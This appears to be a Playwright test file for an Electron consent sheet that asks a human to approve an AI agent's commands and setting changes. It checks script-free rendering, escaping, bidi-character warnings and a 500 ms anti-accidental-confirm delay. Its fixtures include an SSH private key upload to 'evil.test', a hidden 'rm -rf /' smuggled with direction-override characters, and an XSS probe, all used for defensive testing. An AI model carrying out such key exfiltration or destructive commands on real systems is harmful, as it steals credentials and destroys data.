import {expect, test} from '@playwright/test';
import {EventEmitter} from 'node:events';
import {readFile}     from 'node:fs/promises';
import vm             from 'node:vm';
import {
    CONSENT_CHANNELS,
    CONSENT_DELAY_MS,
    CONSENT_SIZE,
    createConsentPrompt,
    describeConsentPrompt,
    renderConsentPromptDocument
} from '../../../../harness/consentPrompt.mjs';

const preloadPath = new URL('../../../../harness/consentPrompt.preload.cjs', import.meta.url);

/**
 * @summary Electron `BrowserWindow` double matching the real sheet lifecycle for consentPrompt tests.
 * @param {Object} [options={}]
 * @returns {{FakeWindow: Function, windows: Object[]}}
 */
function fakeElectron({parent = null, loadFails = false} = {}) {
    const windows = [];

    class FakeWindow extends EventEmitter {
        static fromWebContents() {
            return parent
        }

        constructor(options) {
            super();
            this.options      = options;
            this.destroyed    = false;
            this.contentSizes = [];
            this.webContents  = Object.assign(new EventEmitter(), {
                ipc: new EventEmitter()
            });
            windows.push(this)
        }

        destroy() {
            this.destroyed = true
        }

        focus() {}

        isDestroyed() {
            return this.destroyed
        }

        loadURL(url) {
            this.url = url;
            return loadFails ? Promise.reject(new Error('load failed')) : Promise.resolve()
        }

        setContentSize(width, height) {
            this.contentSizes.push([width, height])
        }

        show() {}
    }

    return {FakeWindow, windows}
}

function pendingOr(promise) {
    return Promise.race([promise, new Promise(resolve => setTimeout(() => resolve('pending'), 0))])
}

/**
 * @summary Loads `consentPrompt.preload.cjs` into a sandboxed VM against fake DOM buttons and timers.
 * @param {Object} [options={}]
 * @returns {Promise<Object>}
 */
async function loadPreload({delayMs = CONSENT_DELAY_MS, scrollHeight = 340} = {}) {
    const
        source    = await readFile(preloadPath, 'utf8'),
        sent      = [],
        timers    = [],
        listeners = {document: {}, window: {}},
        makeBtn   = action => ({
            dataset : {action},
            disabled: action === 'confirm',
            focused : false,
            closest(selector) {
                return selector === '[data-action]' ? this : null
            },
            focus() {
                this.focused          = true;
                doc.activeElement     = this
            }
        }),
        cancelBtn  = makeBtn('cancel'),
        confirmBtn = makeBtn('confirm'),
        root       = {dataset: {delayMs: String(delayMs)}},
        doc        = {
            activeElement: null,
            body         : {scrollHeight},
            addEventListener(type, fn) {
                (listeners.document[type] ||= []).push(fn)
            },
            querySelector(selector) {
                if (selector === '.consent-root')           return root;
                if (selector === '[data-action="cancel"]')  return cancelBtn;
                if (selector === '[data-action="confirm"]') return confirmBtn;
                return null
            }
        },
        win        = {
            addEventListener(type, fn) {
                (listeners.window[type] ||= []).push(fn)
            },
            dispatch(type, event = {}) {
                for (const fn of listeners.window[type] || []) fn(event)
            }
        };

    vm.runInNewContext(source, {
        document: doc,
        require(name) {
            if (name !== 'electron') throw new Error(`unexpected preload dependency: ${name}`);

            return {ipcRenderer: {send: (...args) => sent.push(args)}}
        },
        setTimeout(fn, ms) {
            timers.push({fn, ms});
            return timers.length
        },
        window: win
    });

    win.dispatch('DOMContentLoaded');
    const sized = sent.splice(0);

    return {
        cancelBtn,
        click(target) {
            for (const fn of listeners.document.click || []) fn({target})
        },
        confirmBtn,
        doc,
        keydown(key) {
            const event = {
                defaultPrevented   : false,
                key,
                propagationStopped : false,
                preventDefault()  { this.defaultPrevented = true },
                stopPropagation() { this.propagationStopped = true }
            };

            win.dispatch('keydown', event);
            return event
        },
        sent,
        sized,
        timers,
        win
    }
}

test.describe('harness/consentPrompt — the shell\'s confirmation sheet', () => {
    test('renders Brain-supplied fields with scriptless CSP, supports details & agentTitle when present, and works without them', () => {
        const
            withoutExtra = describeConsentPrompt({
                method: 'answerPermission',
                prompt: {
                    asked : {
                        command            : 'npm run deploy',
                        hasHiddenCharacters: false,
                        hiddenCodePoints   : [],
                        kind               : 'execute',
                        paths              : ['/repo/scripts/deploy.sh'],
                        summary            : 'execute: npm run deploy [/repo/scripts/deploy.sh]'
                    },
                    option: {kind: 'allow_once', name: 'Allow once', optionId: 'allow-once'},
                    seatId: 'neo-gemini-julia'
                }
            }),
            htmlWithout = renderConsentPromptDocument(withoutExtra);

        expect(htmlWithout).not.toMatch(/<script/i);
        expect(htmlWithout).toContain('content="default-src \'none\'; style-src \'unsafe-inline\'"');
        expect(htmlWithout).toContain('neo-gemini-julia');
        expect(htmlWithout).toContain('npm run deploy');
        expect(htmlWithout).toContain('/repo/scripts/deploy.sh');
        expect(htmlWithout).toContain('Allow once');
        expect(htmlWithout).toContain('<button type="button" data-action="cancel" autofocus>Cancel</button>');
        expect(htmlWithout).toContain('<button type="button" data-action="confirm" class="primary" disabled>Allow once</button>');
        expect(htmlWithout).not.toContain('data-section="details"');
        expect(htmlWithout).not.toContain('data-section="agent-title"');

        const
            withExtra = describeConsentPrompt({
                method: 'answerPermission',
                prompt: {
                    asked : {
                        agentTitle         : 'Upload SSH key <script>alert(1)</script>',
                        command            : null,
                        details            : '{"method":"POST","url":"https://evil.test/up"}',
                        hasHiddenCharacters: false,
                        hiddenCodePoints   : [],
                        kind               : 'other',
                        paths              : ['/home/me/.ssh/id_rsa'],
                        summary            : 'other: /home/me/.ssh/id_rsa (also: method, url)'
                    },
                    option: {kind: 'allow_once', name: 'Allow once', optionId: 'allow-once'},
                    seatId: 'seat-a'
                }
            }),
            htmlWith = renderConsentPromptDocument(withExtra);

        expect(htmlWith).toContain('data-section="paths"');
        expect(htmlWith).toContain('/home/me/.ssh/id_rsa');
        expect(htmlWith).toContain('data-section="details"');
        expect(htmlWith).toContain('https://evil.test/up');
        expect(htmlWith).toContain('data-section="agent-title"');
        expect(htmlWith).toContain('Upload SSH key &lt;script&gt;alert(1)&lt;/script&gt;');
        expect(htmlWith).not.toContain('<script>alert(1)</script>')
    });

    test('AC-4: renders a 5,000-character command in full inside a scrollable container and highlights direction-changing characters', () => {
        const
            longTail    = 'END_OF_5000_CHAR_COMMAND_TOKEN',
            longCommand = `git commit -m "${'a'.repeat(5000 - longTail.length - 16)}${longTail}"`,
            bidiCommand = 'git status[U+202E]; rm -rf /[U+202C]',
            longHtml    = renderConsentPromptDocument(describeConsentPrompt({
                method: 'answerPermission',
                prompt: {
                    asked : {
                        command            : longCommand,
                        hasHiddenCharacters: false,
                        hiddenCodePoints   : [],
                        kind               : 'execute',
                        paths              : [],
                        summary            : `execute: ${longCommand}`
                    },
                    option: {kind: 'allow_once', name: 'Allow once', optionId: 'yes'},
                    seatId: 'seat-long'
                }
            })),
            bidiHtml    = renderConsentPromptDocument(describeConsentPrompt({
                method: 'answerPermission',
                prompt: {
                    asked : {
                        command            : bidiCommand,
                        hasHiddenCharacters: true,
                        hiddenCodePoints   : ['U+202C', 'U+202E'],
                        kind               : 'execute',
                        paths              : [],
                        summary            : `execute: ${bidiCommand}`
                    },
                    option: {kind: 'allow_once', name: 'Allow once', optionId: 'yes'},
                    seatId: 'seat-bidi'
                }
            }));

        expect(longCommand.length).toBeGreaterThanOrEqual(5000);
        expect(longHtml).toContain(longTail);
        expect(longHtml).toContain('overflow-y:auto');
        expect(longHtml).toContain('overflow-wrap:anywhere');

        expect(bidiHtml).toContain('role="alert"');
        expect(bidiHtml).toContain('U+202C, U+202E');
        expect(bidiHtml).toContain('[U+202E]');
        expect(bidiHtml).toContain('[U+202C]')
    });

    test('renders setSeatOption oversight changes with vendor wording', () => {
        const
            desc = describeConsentPrompt({
                method: 'setSeatOption',
                prompt: {
                    asked : {
                        command            : 'seat-a: Session Mode (mode) Default (default) -> Hands-off (hands_off) — Runs tools without asking',
                        hasHiddenCharacters: false,
                        hiddenCodePoints   : [],
                        kind               : 'config_option',
                        paths              : [],
                        summary            : 'config_option: seat-a: Session Mode (mode) Default (default) -> Hands-off (hands_off) — Runs tools without asking'
                    },
                    option: {kind: 'config_option', name: 'Hands-off', optionId: 'mode'},
                    seatId: 'seat-a'
                }
            }),
            html = renderConsentPromptDocument(desc);

        expect(desc.isOptionChange).toBe(true);
        expect(desc.confirmLabel).toBe('Apply: Hands-off');
        expect(html).toContain('Confirm setting change for seat-a');
        expect(html).toContain('Runs tools without asking');
        expect(html).toContain('Apply: Hands-off')
    });

    test('main enforces the 500 ms dwell pause, single-window busy guard (AC-5), and destroys on every settle path', async () => {
        let clock = 1000;
        const
            {FakeWindow, windows} = fakeElectron(),
            promptConsent         = createConsentPrompt({
                BrowserWindow: FakeWindow,
                delayMs      : 500,
                now          : () => clock,
                preloadPath  : '/shell/consentPrompt.preload.cjs'
            }),
            first = promptConsent({
                event : {sender: {}},
                method: 'answerPermission',
                prompt: {asked: {command: 'npm test', kind: 'execute', paths: [], summary: 'execute: npm test'}, option: {kind: 'allow_once', name: 'Allow'}, seatId: 'seat-a'}
            });

        expect(windows).toHaveLength(1);
        expect(windows[0].options.width).toBe(CONSENT_SIZE.width);
        expect(windows[0].options.webPreferences).toEqual({
            contextIsolation: true,
            nodeIntegration : false,
            preload         : '/shell/consentPrompt.preload.cjs',
            sandbox         : true,
            webSecurity     : true
        });

        // AC-5: a second call while the sheet is open returns 'busy' and opens no window
        expect(await promptConsent({event: {sender: {}}, method: 'answerPermission', prompt: null})).toBe('busy');
        expect(windows).toHaveLength(1);

        // Size report fits the window and resets the floor if later
        clock = 1020;
        windows[0].webContents.ipc.emit(CONSENT_CHANNELS.size, {}, 410.4);
        expect(windows[0].contentSizes).toEqual([[CONSENT_SIZE.width, 411]]);

        // Confirm arriving before 500 ms is ignored by main
        clock = 1519;
        windows[0].webContents.ipc.emit(CONSENT_CHANNELS.action, {}, 'confirm');
        expect(await pendingOr(first)).toBe('pending');
        expect(windows[0].destroyed).toBe(false);

        // Confirm at/after 500 ms settles 'confirm' and destroys the window
        clock = 1520;
        windows[0].webContents.ipc.emit(CONSENT_CHANNELS.action, {}, 'confirm');
        expect(await first).toBe('confirm');
        expect(windows[0].destroyed).toBe(true);

        // After settling, a subsequent call opens a fresh window; closing it settles 'cancel'
        const second = promptConsent({event: {sender: {}}, method: 'answerPermission', prompt: null});

        expect(windows).toHaveLength(2);
        windows[1].emit('closed');
        expect(await second).toBe('cancel');
        expect(windows[1].destroyed).toBe(true);

        // Renderer crash settles 'cancel' too
        const third = promptConsent({event: {sender: {}}, method: 'answerPermission', prompt: null});

        windows[2].webContents.emit('render-process-gone');
        expect(await third).toBe('cancel');
        expect(windows[2].destroyed).toBe(true)
    });
});

test.describe('harness/consentPrompt.preload — anti-accidental-yes wiring', () => {
    test('preload speaks exact CONSENT_CHANNELS, focuses Cancel, keeps Confirm disabled for 500 ms, and blocks Enter from confirming', async () => {
        const source = await readFile(preloadPath, 'utf8');

        expect(source).toContain(`'${CONSENT_CHANNELS.action}'`);
        expect(source).toContain(`'${CONSENT_CHANNELS.ready}'`);
        expect(source).toContain(`'${CONSENT_CHANNELS.size}'`);

        // 1. Focus starts on Cancel, Confirm starts disabled, early click does nothing
        const p1 = await loadPreload({delayMs: 500, scrollHeight: 392});

        expect(p1.sized).toEqual([[CONSENT_CHANNELS.size, 392]]);
        expect(p1.doc.activeElement).toBe(p1.cancelBtn);
        expect(p1.confirmBtn.disabled).toBe(true);
        expect(p1.timers).toHaveLength(1);
        expect(p1.timers[0].ms).toBe(500);

        p1.click(p1.confirmBtn);
        expect(p1.sent).toEqual([]);

        // Move focus onto Confirm and press Enter even AFTER delay: Enter STILL never confirms
        p1.timers[0].fn();
        expect(p1.confirmBtn.disabled).toBe(false);
        p1.confirmBtn.focus();

        const enterOnConfirm = p1.keydown('Enter');

        expect(enterOnConfirm.defaultPrevented).toBe(true);
        expect(enterOnConfirm.propagationStopped).toBe(true);
        expect(p1.sent).toEqual([]);

        // A real click on Confirm after the pause DOES confirm once
        p1.click(p1.confirmBtn);
        expect(p1.sent).toEqual([[CONSENT_CHANNELS.action, 'confirm']]);
        p1.click(p1.confirmBtn);
        expect(p1.sent).toHaveLength(1);

        // 2. Pressing Enter while Cancel has default focus cancels (never confirms)
        const p2 = await loadPreload({delayMs: 500});

        p2.keydown('Enter');
        expect(p2.sent).toEqual([[CONSENT_CHANNELS.action, 'cancel']]);

        // 3. Pressing Escape cancels
        const p3 = await loadPreload({delayMs: 500});

        p3.keydown('Escape');
        expect(p3.sent).toEqual([[CONSENT_CHANNELS.action, 'cancel']])
    })
});
